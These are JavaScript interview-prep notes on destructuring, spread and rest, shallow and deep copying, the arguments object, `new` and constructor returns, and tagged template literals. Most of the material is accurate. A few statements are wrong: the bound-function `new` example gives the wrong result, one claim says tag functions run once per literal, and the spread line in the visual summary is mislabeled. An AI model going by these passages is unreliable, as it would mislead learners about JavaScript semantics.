| **Rest**          | `...`      | Collect remaining | Arrays, Objects          | Must be last            |
| **Spread**        | `...`      | Expand data       | Arrays, Objects, Strings | Shallow copy            |

---

## **16️⃣ Visual Summary**

```
Destructuring:   [a, b] = [1, 2]
→ a=1, b=2

Rest:            [a, ...b] = [1,2,3]
→ a=1, b=[2,3]

Spread:          [a, ...b] = [1, ...[2,3]]
→ [1,2,3]
```

---

## **17️⃣ Interview Summary**

> “Destructuring extracts values from arrays/objects.
> Rest (`...`) collects remaining items.
> Spread (`...`) expands or merges items.
> Spread creates shallow copies and works for arrays, objects, and iterables.
> Rest must appear last and cannot precede other properties.”

---

## **18️⃣ Mnemonic**

> **Destructuring = Unpack**
> **Rest = Collect**
> **Spread = Expand**

---



# Spread vs Rest — Memory Diagrams

## 1) Array: Spread (expands / copies references)

```js
const src = [{id:1}, {id:2}];
const dst = [...src]; // shallow copy of array; elements (objects) are shared
dst[0].id = 99;
```

**Memory**

```
src ──► [ ref#A, ref#B ]
dst ──► [ ref#A, ref#B ]

ref#A ──► { id: 99 }   // same object seen by both arrays
ref#B ──► { id: 2  }
```

**Takeaway:** spread copies the **container**, not the nested objects.

---

## 2) Object: Spread (expands / copies references)

```js
const src = { u: {id:1}, v: 10 };
const dst = { ...src }; // shallow copy of top-level props
dst.u.id = 77;
```

**Memory**

```
src ──► { u: ref#U, v: 10 }
dst ──► { u: ref#U, v: 10 }

ref#U ──► { id: 77 }   // shared nested object
```

**Takeaway:** nested references are shared.

---

## 3) Array/Object: Rest (collects remaining into a new container)

### Array Rest

```js
const arr = [a, b, c, d];
const [x, ...rest] = arr;
```

**Memory**

```
arr  ──► [ a, b, c, d ]
x    ──► a
rest ──► [ b, c, d ]   // new array, but elements are same references/values
```

### Object Rest

```js
const obj = { a: {n:1}, b: 2, c: 3 };
const { a, ...rest } = obj;
```

**Memory**

```
obj   ──► { a: ref#A, b: 2, c: 3 }
a     ──► ref#A
rest  ──► { b: 2, c: 3 }  // new object; nested refs still shared if any
ref#A ──► { n: 1 }
```

**Takeaway:** rest creates a **new container**, but reuses nested references.

---

# Shallow vs Deep Copy — Visualization

## 4) Shallow Copy (spread, Object.assign, Array.slice, etc.)

```js
const src = { n: { x: 1 }, a: [1,2] };
const shallow = { ...src };
shallow.n.x = 9;
shallow.a.push(3);
```

**Memory**

```
src     ──► { n: ref#N, a: ref#A }
shallow ──► { n: ref#N, a: ref#A }

ref#N ──► { x: 9 }      // same object mutated via either reference
ref#A ──► [1,2,3]       // same array mutated via either reference
```

**Effect:** inner structures are **shared** → mutations reflect in both.

---

## 5) Deep Copy (recursively clones nested structures)

### Example (structuredClone / JSON trick / custom deepClone)

```js
const src = { n: { x: 1 }, a: [1,2] };
const deep = structuredClone(src);  // or a proper deepClone()
deep.n.x = 9;
deep.a.push(3);
```

**Memory**

```
src  ──► { n: ref#N1, a: ref#A1 }      deep ──► { n: ref#N2, a: ref#A2 }

ref#N1 ──► { x: 1 }                     ref#N2 ──► { x: 9 }   // different objects
ref#A1 ──► [1,2]                        ref#A2 ──► [1,2,3]    // different arrays
```

**Effect:** inner structures are **independent** → mutations don’t leak.

---

## 6) Mixed Structure Reality Check

```js
const src = { u: [{id:1}, {id:2}], meta: { page: 1 } };

// Shallow:
const s1 = { ...src };
// u (array) and its items are shared; meta is shared

// Deep:
const d1 = structuredClone(src);
// u and its items are new copies; meta is a new copy
```

**Shallow Memory**

```
src ──► { u: ref#U, meta: ref#M }
s1  ──► { u: ref#U, meta: ref#M }

ref#U ──► [ ref#A, ref#B ]
ref#A ──► { id: 1 }
ref#B ──► { id: 2 }
ref#M ──► { page: 1 }
```

**Deep Memory**

```
src ──► { u: ref#U1, meta: ref#M1 }     d1 ──► { u: ref#U2, meta: ref#M2 }

ref#U1 ──► [ ref#A1, ref#B1 ]           ref#U2 ──► [ ref#A2, ref#B2 ]
ref#A1 ──► { id: 1 }                     ref#A2 ──► { id: 1 }
ref#B1 ──► { id: 2 }                     ref#B2 ──► { id: 2 }
ref#M1 ──► { page: 1 }                   ref#M2 ──► { page: 1 }
```

---

# Quick Rules (don’t screw these up)

* **Spread** creates a **new container**; inner references are **shared** (shallow).
* **Rest** creates a **new container** during destructuring; inner references are **shared**.
* **Shallow copy**: top-level only; nested objects/arrays remain shared.
* **Deep copy**: clones recursively; nested structures become independent.
* **structuredClone** handles most built-ins (Map, Set, Date, RegExp, typed arrays).
  JSON trick loses functions, `undefined`, `Symbol`, `Date` precision, `Map/Set`, circular refs.

---

# Fast Examples (sanity checks)

**Spread vs Rest**

```js
// Spread (expand)
const a1 = [1,2];
const a2 = [...a1, 3];   // [1,2,3]

// Rest (collect)
const [h, ...t] = [1,2,3]; // h=1, t=[2,3]
```

**Shallow leak**

```js
const obj = { n: { x: 1 } };
const s  = { ...obj };
s.n.x = 9;        // obj.n.x is now 9 (shared)
```

**Deep safe**

```js
const obj = { n: { x: 1 } };
const d = structuredClone(obj);
d.n.x = 9;        // obj.n.x stays 1 (independent)
```



# ⚔️ **Spread vs Rest vs Arguments Object — Complete JavaScript Deep-Dive**

These three — **Spread syntax (`...`)**, **Rest parameters (`...`)**, and the **`arguments` object** — look similar but behave *completely differently* depending on context.

This topic tests whether you *truly* understand how functions, arrays, and parameter handling work internally in JavaScript.

Let’s go through every detail, including memory model, scope, and gotchas — **no loopholes left**.

---

## 🧠 1. The Core Concept

They all deal with **multiple values**, but their *direction* and *context* differ.

| Feature                | Context                | Direction            | Purpose                                              |
| ---------------------- | ---------------------- | -------------------- | ---------------------------------------------------- |
| **Spread (`...`)**     | In expressions         | “Expands”            | Expands iterable into individual elements            |
| **Rest (`...`)**       | In function parameters | “Collects”           | Gathers individual arguments into an array           |
| **`arguments` object** | Inside functions       | Special pseudo-array | Contains all passed arguments (regardless of params) |

---

# 🔹 2. SPREAD SYNTAX (`...`)

Spread **expands** iterables (arrays, strings, sets, maps, etc.) into individual elements.

---

### ✅ 2.1 Basic Example

```js
const arr = [1, 2, 3]
console.log(...arr) // 1 2 3
```

Equivalent to writing:

```js
console.log(1, 2, 3)
```

---

### ⚙️ 2.2 Uses of Spread

#### (a) Copy Arrays

```js
const a = [1, 2]
const b = [...a]
console.log(b) // [1, 2]
```

#### (b) Merge Arrays

```js
const merged = [1, ...[2, 3], 4]
```

#### (c) Spread in Function Calls

```js
function add(a, b, c) {
  return a + b + c
}
const nums = [1, 2, 3]
console.log(add(...nums)) // 6
```

#### (d) Convert Iterables → Array

```js
console.log([...'abc']) // ['a', 'b', 'c']
```

---

### ⚡ 2.3 Spread Works Only on Iterables

```js
const obj = {a:1,b:2}
console.log([...obj]) // ❌ TypeError: obj is not iterable
```

---

### 🔩 2.4 Spread in Objects (ES2018+)

```js
const a = {x:1}
const b = {y:2}
const merged = {...a, ...b} // {x:1, y:2}
```

Order matters:

```js
{...{x:1}, x:5} // {x:5}
```

---

### ⚙️ 2.5 Spread Copies Only *Own* Enumerable Properties

```js
const base = Object.create({ hidden: 10 })
base.visible = 20
console.log({...base}) // { visible: 20 }
```

---

### 🧱 2.6 Shallow Copy Warning

```js
const arr = [[1], [2]]
const copy = [...arr]
arr[0][0] = 99
console.log(copy[0][0]) // 99 → shallow copy!
```

---

# 🔹 3. REST PARAMETERS (`...`)

Rest **collects** multiple arguments into an array.

Defined only in **function parameter position**.

---

### ✅ 3.1 Basic Example

```js
function sum(...nums) {
  return nums.reduce((a, b) => a + b)
}
console.log(sum(1, 2, 3)) // 6
```

---

### ⚙️ 3.2 Rules of Rest Parameters

* Must be **last** parameter.
* Only **one rest** allowed per function.
* Creates a **real array** (not like `arguments`).

```js
function test(a, ...rest) {
  console.log(a, rest)
}
test(1, 2, 3) // 1 [2,3]
```

---

### ⚡ 3.3 Rest vs Spread — Mirror Relationship

| Role       | Description                | Example                |
| ---------- | -------------------------- | ---------------------- |
| **Rest**   | Packs values into an array | `function fn(...args)` |
| **Spread** | Unpacks iterable elements  | `fn(...array)`         |

```js
function print(...args) { console.log(args) }
print(...[1, 2, 3]) // [1,2,3]
```

---

### 🧩 3.4 Rest is Array, `arguments` is Not

```js
function show(...x) {
  console.log(Array.isArray(x)) // true
}
show(1, 2, 3)
```

---

### ⚙️ 3.5 Destructuring with Rest

#### Arrays

```js
const [a, ...rest] = [1, 2, 3]
console.log(a, rest) // 1 [2,3]
```

#### Objects

```js
const {x, ...rest} = {x:1, y:2, z:3}
console.log(rest) // {y:2, z:3}
```

---

# 🔹 4. ARGUMENTS OBJECT

A special *array-like* object accessible inside **non-arrow functions**.
It represents **all** arguments passed to the function.

---

### ✅ 4.1 Example

```js
function show() {
  console.log(arguments)
}
show(1, 2, 3)
// Arguments(3) [1, 2, 3, callee: f, Symbol(Symbol.iterator): ƒ]
```

---

### ⚙️ 4.2 Key Properties

| Property                                | Description                                                     |
| --------------------------------------- | --------------------------------------------------------------- |
| `arguments.length`                      | Number of arguments actually passed                             |
| `arguments[i]`                          | Access by index                                                 |
| `arguments.callee`                      | Reference to the current function *(deprecated in strict mode)* |
| Not an array                            | No `map()`, `forEach()`, etc.                                   |
| Can convert via `Array.from(arguments)` |                                                                 |

---

### 🧠 4.3 `arguments` vs Parameters

```js
function demo(a, b) {
  console.log(a, b)
  console.log(arguments[0], arguments[1])
}
demo(10, 20)
```

Both show `10 20`.

But **in strict mode**, `arguments` and named parameters **are decoupled**.

---

### ⚔️ 4.4 In Non-Strict Mode (Linked)

```js
function f(a) {
  a = 99
  console.log(arguments[0])
}
f(1) // 99 (linked)
```

### ⚙️ In Strict Mode (Unlinked)

```js
"use strict"
function f(a) {
  a = 99
  console.log(arguments[0])
}
f(1) // 1 (not linked)
```

---

### 🧩 4.5 `arguments` Not Available in Arrow Functions

```js
const arrow = () => console.log(arguments)
arrow(1, 2, 3) // ❌ ReferenceError
```

But you can use rest parameters instead:

```js
const arrow = (...args) => console.log(args)
```

---

## ⚡ 5. Comparison Summary

| Feature            | Spread (`...`)    | Rest (`...`)    | `arguments`         |
| ------------------ | ----------------- | --------------- | ------------------- |
| Purpose            | Expand            | Collect         | Reflect passed args |
| Context            | Expressions       | Function params | Inside functions    |
| Type               | Operator          | Syntax          | Object              |
| Output             | Individual values | Array           | Array-like          |
| Converts           | Iterable → values | Values → array  | Function call args  |
| Works in arrow fn  | ✅                 | ✅               | ❌                   |
| Allows multiple    | ✅                 | ❌               | N/A                 |
| Access named args  | N/A               | ✅               | ✅                   |
| Strict mode effect | None              | None            | Decouples           |

---

## 🧠 6. Practical Examples

### (a) Rest in Function Parameters

```js
function join(separator, ...words) {
  return words.join(separator)
}
join("-", "JS", "Rocks", "Hard") // "JS-Rocks-Hard"
```

---

### (b) Spread for Array Copy & Merge

```js
const arr1 = [1, 2]
const arr2 = [3, 4]
const all = [...arr1, ...arr2]
```

---

### (c) Combine Rest + Spread

```js
function print(...args) {
  console.log(...args)
}
print(1, 2, 3) // same as console.log(1, 2, 3)
```

---

### (d) Using `arguments` for Backward Compatibility

```js
function legacy() {
  const args = Array.from(arguments)
  return args.reduce((a, b) => a + b)
}
```

---

### (e) Mixing Parameters with Rest

```js
function greet(greeting, ...names) {
  return `${greeting} ${names.join(", ")}`
}
greet("Hi", "Arjuna", "Rawat") // "Hi Arjuna, Rawat"
```

---

# ⚔️ 7. Real Interview Traps

### Trap 1 — Spread vs Rest Confusion

```js
function f(...args) { console.log(args) }
f(1, [2,3]) // [1, [2,3]]
f(...[1, [2,3]]) // [1, [2,3]]
```

Same output, but the **position** of spread determines its effect.

---

### Trap 2 — Spread Needs Iterables

```js
const obj = {a:1}
console.log(...obj) // ❌ Error
```

---

### Trap 3 — Arguments Object in Arrow

```js
const f = () => console.log(arguments)
f(1,2,3) // ❌ ReferenceError
```

---

### Trap 4 — Linked vs Unlinked

```js
function demo(a) {
  arguments[0] = 99
  console.log(a)
}
demo(1) // 99 in non-strict, 1 in strict
```

---

### Trap 5 — Object Spread Overwrite Order

```js
const a = {x:1}, b = {x:2, y:3}
console.log({...a, ...b}) // {x:2, y:3}
```

---

# 🧩 8. Internal Flow Visualization

```
function add(...nums) {  ← Rest collects args into array
   return nums.reduce((a,b)=>a+b)
}

const arr = [1,2,3]
add(...arr)              ← Spread expands array elements
```

---

# 🧾 9. Memory & Performance Notes

| Feature   | Memory Allocation           | Notes                    |
| --------- | --------------------------- | ------------------------ |
| Spread    | New array/object created    | Shallow copy only        |
| Rest      | New array per call          | Allocates per invocation |
| Arguments | Live reference (non-strict) | Faster but outdated      |

---

# ⚙️ 10. Modern Best Practices

✅ Prefer **rest parameters** over `arguments` — clearer, safer, true arrays.
✅ Use **spread** for copying & merging, not manual loops.
✅ Avoid `arguments.callee` — deprecated in strict mode.
✅ Use destructuring with rest for flexible APIs.

---

# 🧠 11. Rapid Fire (Interview Mode)

1. Spread vs Rest difference in one line?
   → Spread **expands**, Rest **collects**.

2. Can rest appear in object destructuring?
   → Yes (`{a, ...rest}`).

3. Can you have multiple rest params?
   → No, only one, at the end.

4. Is spread shallow or deep copy?
   → Shallow.

5. Can you spread a string?
   → Yes → `"abc"` → `['a', 'b', 'c']`.

6. Is `arguments` an array?
   → No (array-like).

7. Can arrow functions use `arguments`?
   → No.

8. Are rest and arguments linked to named params?
   → Rest → No; Arguments → Yes (non-strict).

9. How to convert `arguments` to array?
   → `Array.from(arguments)` or `[...arguments]`.

10. What happens if you spread a non-iterable?
    → TypeError.

---

# 🧩 12. Summary Table

| Feature       | Type       | Syntax              | Iterates      | Produces        | Used In                | Strict Behavior                 |
| ------------- | ---------- | ------------------- | ------------- | --------------- | ---------------------- | ------------------------------- |
| **Spread**    | Expression | `...iterable`       | Over iterable | Expanded values | Arrays, function calls | None                            |
| **Rest**      | Parameter  | `function(...args)` | N/A           | Array           | Function params        | None                            |
| **Arguments** | Object     | Implicit            | Indexed args  | Array-like      | Inside functions       | Linked pre-ES5, unlinked strict |

---

# ⚡ Final Takeaway

* `...` **Spread** → expands elements (outward).
* `...` **Rest** → gathers arguments (inward).
* **`arguments`** → legacy object, not real array.
* **Use rest** in new code; **spread** for merging and calling.
* **Never mix up direction** — spread = explode 🔥, rest = gather 🌀.

---


# everything about `new`, constructor behavior, and return rules

---

# 📘 1. What `new` Really Does

When you call:

```js
const obj = new Constructor(args)
```

the engine performs **exactly** these steps (ECMAScript spec sequence):

1. **Create a new empty object** — `{}`
   → internally called *OrdinaryObjectCreate(Constructor.prototype)*
   → links `obj.__proto__` to `Constructor.prototype`.

2. **Bind `this`** to that new object inside the constructor.

3. **Execute the constructor function** (with `this` referring to that new object).

4. **Check the return value**:

   * If constructor returns **an object** → that object is the result.
   * If constructor returns **a primitive** (string, number, boolean, etc.) → it’s ignored, and the new object is returned.

5. **If no `return`**, it returns `this` (the created object) automatically.

That’s the full mechanism.

---

# ⚙️ 2. Constructors (Function vs Class)

| Aspect                                   | Function Constructor                 | ES6 Class                       |
| ---------------------------------------- | ------------------------------------ | ------------------------------- |
| Callable without `new`                   | Allowed (but may not work logically) | ❌ Throws `TypeError`            |
| Implicit `return this`                   | ✅ Yes                                | ✅ Yes                           |
| Explicit object return                   | ✅ Allowed                            | ✅ Allowed                       |
| Explicit primitive return                | ✅ Ignored                            | ✅ Ignored                       |
| Must call `super()` in derived           | ❌ N/A                                | ✅ Mandatory before using `this` |
| Can use `new.target`                     | ✅ Yes                                | ✅ Yes                           |
| Prototype property created automatically | ✅ Yes                                | ✅ Yes                           |

---

# 🧩 3. Detailed Example

```js
function Person(name) {
  this.name = name
  // implicit return this
}

const p = new Person("Arjuna")

p.name // "Arjuna"
```

Internally:

```
1. Create empty object → {}
2. Set __proto__ → Person.prototype
3. Call Person with this → { name: "Arjuna" }
4. No return → return this
```

---

# 💥 4. Return Behavior in Constructors

| Return Type          | What Happens                                   |
| -------------------- | ---------------------------------------------- |
| No return            | Returns the newly created object (`this`)      |
| Return object        | Returns that object instead of `this`          |
| Return primitive     | Ignored — returns `this`                       |
| In class constructor | Same, but must call `super()` first if derived |

### Example:

```js
function A() {
  this.x = 10
  return { y: 20 }
}
console.log(new A()) // { y: 20 }
```

```js
function B() {
  this.x = 10
  return 5
}
console.log(new B()) // { x: 10 }
```

```js
class C {
  constructor() {
    this.a = 1
    return { b: 2 }
  }
}
console.log(new C()) // { b: 2 }
```

---

# 🧠 5. `new.target`

Special meta-property inside constructors or classes.

* Refers to the **constructor that was directly called with `new`**.
* Useful for enforcing abstract classes or creating factories.

```js
function Base() {
  if (new.target === Base) throw new Error("Abstract class")
}
class A extends Base {}
new A() // ✅
new Base() // ❌
```

---

# 🧬 6. Prototype Link Setup

When using `new`:

```
instance.__proto__ === Constructor.prototype
Constructor.prototype.constructor === Constructor
```

Example:

```js
function Car() {}
const c = new Car()
c.__proto__ === Car.prototype // true
```

If you manually assign a new prototype object, remember to reset the constructor:

```js
Car.prototype = { wheels: 4 }
Car.prototype.constructor = Car
```

---

# ⚖️ 7. Comparison: `new` vs `Object.create()`

| Feature              | `new Constructor()`                    | `Object.create(proto)`        |
| -------------------- | -------------------------------------- | ----------------------------- |
| Runs constructor     | ✅ Yes                                  | ❌ No                          |
| Prototype link       | ✅ Constructor.prototype                | ✅ `proto` argument            |
| Supports inheritance | ✅ Built-in via `super`/prototype chain | ✅ Manual                      |
| Handles return rules | ✅ (object override)                    | ❌ Just returns created object |
| Sets `this`          | ✅ Yes                                  | ❌ You set manually            |

Example:

```js
function X() { this.name = "hi" }
const a = new X()
const b = Object.create(X.prototype)
X.call(b)
```

---

# 🔥 8. Edge Cases / Gotchas

### Case 1: Constructor returns an object

```js
function F() { this.a = 1; return { b: 2 } }
new F() // { b: 2 }
```

### Case 2: Constructor returns primitive

```js
function F() { this.a = 1; return 5 }
new F() // { a: 1 }
```

### Case 3: Forget `new`

```js
function F() { this.x = 1 }
F() // adds x to global (or undefined in strict mode)
```

Solution: Enforce `new`:

```js
function F() {
  if (!(this instanceof F)) return new F()
  this.x = 1
}
```

### Case 4: Class constructors must use `new`

```js
class F {}
F() // TypeError
```

### Case 5: Derived class must call `super()` before using `this`

```js
class A {}
class B extends A {
  constructor() {
    this.x = 1 // ❌ ReferenceError
    super()
  }
}
```

---

# 🔍 9. `new` with Built-ins

Some built-ins require `new`, some don’t.

| Built-in                           | `new` required | Behavior                           |
| ---------------------------------- | -------------- | ---------------------------------- |
| `Date`                             | ✅              | Without `new`, returns date string |
| `Error`                            | Optional       | With or without new both fine      |
| `RegExp`                           | Optional       | Same behavior                      |
| `Array`                            | Optional       | Same behavior                      |
| `Function`                         | Optional       | Same behavior                      |
| `Symbol`                           | ❌              | Throws TypeError                   |
| `BigInt`                           | ❌              | Throws TypeError                   |
| `Map`, `Set`, `WeakMap`, `WeakSet` | ✅              | Must use new                       |

---

# 🧠 10. Inheritance with `new` and `super`

When using `new SubClass()`:

1. JS creates a `this` for the derived class.
2. But it can’t use it until the parent constructor finishes.
3. So it runs `super()` first → parent initializes its part.
4. Then the subclass adds its own fields.

```js
class Base { constructor() { this.a = 1 } }
class Sub extends Base { constructor() { super(); this.b = 2 } }
new Sub() // { a:1, b:2 }
```

---

# 🧱 11. `new` and Bound Functions

`bind()` changes how `this` behaves — but `new` ignores the bound `this`.
When used with `new`, the bound `this` is **ignored**, though default arguments still apply.

```js
function F(x) { this.x = x }
const G = F.bind({ y: 1 }, 5)
new G(10).x // 10, not 5
```

---

# ⚔️ 12. Common Interview Traps

### Q1: What happens if a constructor returns a primitive?

→ It’s ignored; `this` is returned.

### Q2: What if a constructor returns an object?

→ That object replaces `this`.

### Q3: What’s `new.target`?

→ Constructor reference used with `new`.

### Q4: Difference between class and function constructor?

→ Classes can’t be called without `new`, are always strict mode, and must call `super()` in derived classes.

### Q5: What happens if you forget `new`?

→ `this` becomes `undefined` in strict mode (or `window` otherwise).

### Q6: Can you manually call a constructor without `new`?

→ Yes, but it’ll run as a normal function (no object auto-created, no prototype linking).

### Q7: What does `instanceof` check?

→ Checks prototype chain link: `obj.__proto__` chain includes `Constructor.prototype`.

### Q8: What’s difference between `new` and `Object.create()`?

→ `new` runs constructor; `Object.create()` just links prototype.

### Q9: Can you return something different from a class constructor?

→ Yes, if it’s an object; primitives are ignored.

### Q10: How to make a function safe from missing `new`?

→ `if (!(this instanceof F)) return new F()`.

---

# 🧾 13. Visualization of `new`

```
function Foo() {}
new Foo()
↓
1. obj = {}
2. obj.__proto__ = Foo.prototype
3. Foo.call(obj)
4. return obj
```

---

# 🧮 14. Comparison Summary

| Behavior               | `function Constructor()` | `class Constructor`  |
| ---------------------- | ------------------------ | -------------------- |
| Called without `new`   | Allowed (bug-prone)      | ❌ Throws TypeError   |
| `return` object        | Replaces `this`          | Replaces `this`      |
| `return` primitive     | Ignored                  | Ignored              |
| Must call `super()`    | ❌                        | ✅ if extends another |
| Implicit return        | `this`                   | `this`               |
| `new.target` available | ✅                        | ✅                    |
| Auto strict mode       | ❌                        | ✅                    |

---

# ⚡ Rapid Fire Summary

* `new` → creates object + binds `this` + links prototype + executes constructor.
* Constructors ignore primitive returns.
* Constructors can override `this` only by returning an object.
* Classes = strict constructors with TDZ and enforced `new`.
* `new.target` = meta reference for abstract/ inheritance checks.
* `super()` must run before `this` in derived classes.
* Forgetting `new` = silent global pollution (in sloppy mode).

---



# 🧱 **Template Literals & Tagged Templates — Full Internal Deep Dive**

Template Literals are far more than “strings with backticks.”
They form the **foundation of string interpolation**, **multi-line text**, and even **domain-specific languages** through Tagged Templates.

Let’s cover everything: mechanics, interpolation, escaping, tagging, real-world use, and interview-level internals — no gaps.

---

## 🧠 1. What Are Template Literals?

Template Literals are strings defined with **backticks** (`` ` ``) instead of quotes (`"` or `'`).

They allow:

1. **Interpolation** → `${expression}`
2. **Multi-line strings**
3. **Tagged templates** (advanced syntax control)

---

## ⚙️ 2. Basic Syntax

```js
const name = "Arjuna"
const msg = `Hello, ${name}!`
console.log(msg) // Hello, Arjuna!
```

`"${...}"` can include **any valid JS expression** — not just variables.

```js
const a = 5, b = 10
console.log(`Sum = ${a + b}`) // Sum = 15
```

---

## 🧩 3. Expression Interpolation Details

Inside `${}` you can:

* Access variables
* Perform operations
* Call functions
* Use ternaries

Example:

```js
const user = { name: "Arjuna", age: 27 }
console.log(`User: ${user.name}, Age next year: ${user.age + 1}`)
```

---

## ⚙️ 4. Multi-Line Strings

Unlike normal strings, backticks allow real line breaks:

```js
const msg = `This is line 1
This is line 2`
console.log(msg)
```

Output includes the newline.
With `'` or `"`, you’d need `\n`.

---

## 🔩 5. Escaping Characters

You can escape backticks and `${}` like this:

```js
const text = `Use \`backticks\` and not \${variable}`
```

---

## ⚙️ 6. Nesting Template Literals

You can nest by placing one inside interpolation:

```js
const x = 10
const str = `Outer says: ${`Inner value: ${x}`}`
```

---

## 🧱 7. Template Literal Internals

Under the hood, a template literal compiles to **string concatenation** with evaluated expressions.

```js
const name = "Arjuna"
const str = `Hi ${name}!`
```

Is equivalent to:

```js
"Hi " + name + "!"
```

But template literals are safer, cleaner, and support advanced syntax (tags, raw strings).

---

# 🧩 **Tagged Template Literals**

---

## ⚙️ 8. What Is a Tagged Template?

A **tag function** lets you *customize* how template literals are processed.

Syntax:

```js
tagFunction`Hello ${name}, your age is ${age}`
```

The tag function receives:

1. **Array of literal strings**
2. **Values of each interpolation**

Example:

```js
function tag(strings, ...values) {
  console.log(strings)
  console.log(values)
}
const name = "Arjuna"
const age = 27
tag`Hello ${name}, age ${age}`
```

Output:

```js
[ 'Hello ', ', age ', '' ]
[ 'Arjuna', 27 ]
```

---

## 🧱 9. Return Value

Whatever the tag function returns becomes the result of the template literal.

```js
function upper(strings, ...values) {
  return strings.reduce((out, str, i) =>
    out + str + (values[i] ? String(values[i]).toUpperCase() : "")
  , "")
}

const msg = upper`Name: ${"arjuna"} Age: ${27}`
console.log(msg) // Name: ARJUNA Age: 27
```

---

## ⚙️ 10. Tagged Template Internals

When you write:

```js
tag`Hi ${name}!`
```

JS internally calls:

```js
tag(["Hi ", "!"], name)
```

So:

* **`strings`** is a frozen array (`raw` property available)
* **`values`** are expression results

---

## 🧩 11. `strings.raw` — Access Raw Characters

Useful for escaping or preserving special characters like `\n` or Unicode sequences.

```js
function rawTag(strings, ...values) {
  console.log(strings.raw)
}
rawTag`Line1\nLine2`
```

Output:

```
["Line1\\nLine2"]
```

`strings.raw` keeps escape sequences **uninterpreted**.

---

## ⚙️ 12. Real Example — Escaping HTML (XSS Safe Template)

```js
function safeHTML(strings, ...values) {
  const escape = s => s.replace(/&/g, "&amp;")
                      .replace(/</g, "&lt;")
                      .replace(/>/g, "&gt;")
                      .replace(/"/g, "&quot;")
  return strings.reduce((res, str, i) =>
    res + str + (values[i] ? escape(String(values[i])) : ""), "")
}

const name = "<script>"
console.log(safeHTML`<div>${name}</div>`)
```

Output:

```
<div>&lt;script&gt;</div>
```

This is how frameworks like **lit-html** and **Emotion** implement secure templating.

---

## 🧩 13. Advanced Example — Expression Formatting

```js
function format(strings, ...values) {
  return strings.reduce((out, str, i) => {
    let val = values[i]
    if (typeof val === "number") val = val.toFixed(2)
    return out + str + (val ?? "")
  }, "")
}
const price = 123.456
console.log(format`Total: $${price}`) // Total: $123.46
```

---

## 🧠 14. Tag Function Signature

```js
function tag(strings, ...values) {
  // strings = ["literal1", "literal2", ...]
  // values = [expression1, expression2, ...]
}
```

* `strings.length = values.length + 1`
* `strings` is an immutable array
* `strings.raw` exists for raw text

---

## ⚙️ 15. Tagged Templates vs Normal Templates

| Feature              | Normal Template      | Tagged Template             |
| -------------------- | -------------------- | --------------------------- |
| Syntax               | `` `Hi ${x}` ``      | `tag\`Hi ${x}``             |
| Control over parsing | ❌                    | ✅                           |
| Custom escaping      | ❌                    | ✅                           |
| Returns string only  | ✅                    | Can return any type         |
| Used for             | Simple interpolation | DSLs, sanitization, styling |

---

## ⚔️ 16. Practical Uses in Real Libraries

| Library / Tool          | Example                                       |
| ----------------------- | --------------------------------------------- |
| **Styled Components**   | `styled.div\`color: ${props => props.color}`` |
| **GraphQL**             | `gql\`query { users { id name } }``           |
| **lit-html**            | `html\`<p>${text}</p>``                       |
| **Emotion / CSS-in-JS** | `css\`background: ${color};``                 |

All of these use **tagged template literals** to parse string fragments into structured data (CSS rules, ASTs, etc.).

---

## 🧩 17. Template Literal Evaluation Steps (Internals)

For:

```js
tag`A${1}B${2}C`
```

JS engine does:

1. Create strings array `["A", "B", "C"]`
2. Evaluate interpolations `[1, 2]`
3. Call tag as:

   ```js
   tag(["A", "B", "C"], 1, 2)
   ```
4. Tag function decides how to combine them.

---

## 🧱 18. Tagged Template Can Return Any Type

It doesn’t have to return strings.

```js
function jsonTag(strings, ...values) {
  return values.reduce((obj, val, i) => {
    obj[strings[i].trim()] = val
    return obj
  }, {})
}

const data = jsonTag`name ${"Arjuna"} age ${27}`
console.log(data) // { name: "Arjuna", age: 27 }
```

---

## ⚡ 19. Security & Performance

* Tagged templates allow **custom sanitization**.
* Avoid string concatenation for user inputs — tag functions can **prevent injection attacks**.
* Tag functions are executed **once per literal**, not per runtime string creation.

---

## 🧩 20. Edge Cases

### (a) Empty Template

```js
`` // ""
```

### (b) Single Expression

```js
const msg = `${123}` // "123"
```

### (c) Nested Tags

You can use tags that return another tag.

```js
function outer(strings, ...values) {
  return (strings.join("") + values.join("")).toUpperCase()
}
outer`Hello ${"world"}` // "HELLO WORLD"
```

### (d) Template Caching

Engines cache literal parts for reuse — performance optimization for repeated tagged calls.

---

## 🧠 21. Rapid Fire (Interview Mode)

1. Are template literals immutable? → Yes.
2. What do backticks enable? → Interpolation, multi-lines, tagging.
3. Difference between `"Hello"` and `` `Hello` ``? → Syntax; backticks allow expressions.
4. Can `${}` contain a function call? → Yes.
5. Are template literals type-safe? → No; they’re evaluated at runtime.
6. What is a tagged template? → A function preprocessing a template.
7. Can a tag return non-string? → Yes, any value.
8. How to get raw string (with escapes)? → `strings.raw`.
9. How many strings in the `strings` array? → `values.length + 1`.
10. Do template literals auto-trim whitespace? → No.
11. Are they more secure? → Only if used with sanitizing tag.
12. Are tagged templates evaluated before or after interpolation? → Before final concatenation (expressions evaluated first).
13. What’s `${}` evaluated into? → String representation of expression.
14. Can you use backticks in JSON? → No; not valid JSON syntax.
15. What’s the return type of a tag? → Whatever the tag function returns.

---

## ⚔️ 22. Comparison Summary

| Feature             | Template Literal | Tagged Template                   |
| ------------------- | ---------------- | --------------------------------- |
| Expression Support  | ✅                | ✅                                 |
| Multi-line          | ✅                | ✅                                 |
| Control Over Output | ❌                | ✅                                 |
| Raw Access          | ❌                | ✅ (`strings.raw`)                 |
| Custom Escaping     | ❌                | ✅                                 |
| Return Type         | Always string    | Any type                          |
| Used In             | Simple strings   | Frameworks, DSLs, Safe templating |

---

## 🧩 23. Real-World Example — CSS Builder

```js
function css(strings, ...values) {
  return strings.reduce((css, str, i) =>
    css + str + (values[i] ?? ""), "")
}

const color = "red"
console.log(css`
  body {
    color: ${color};
    background: white;
  }
`)
```

---

## ⚙️ 24. Diagram — Tagged Template Flow

```
          ┌────────────────────┐
          │  tag`Hello ${x}`   │
          └────────────────────┘
                     │
                     ▼
  +---------------------------+
  |   tag(["Hello ", ""], x)  |
  +---------------------------+
                     │
                     ▼
           Returned value replaces literal
```

---

## ⚡ 25. Summary Table — Key Insights

| Concept                  | Description                             |
| ------------------------ | --------------------------------------- |
| Template Literal         | String literal using backticks          |
| Expression Interpolation | `${expression}` syntax                  |
| Multi-line               | Supported natively                      |
| Tag Function             | Intercepts template for processing      |
| `strings.raw`            | Accesses literal escapes                |
| Return Type              | Any                                     |
| Common Uses              | Sanitization, styling, templating, DSLs |

---

## 🧠 TL;DR

* Template Literals = **smart strings**
* `${}` → **evaluated expressions**
* Tagged Templates → **custom preprocessor functions**
* `strings.raw` → **unescaped text access**
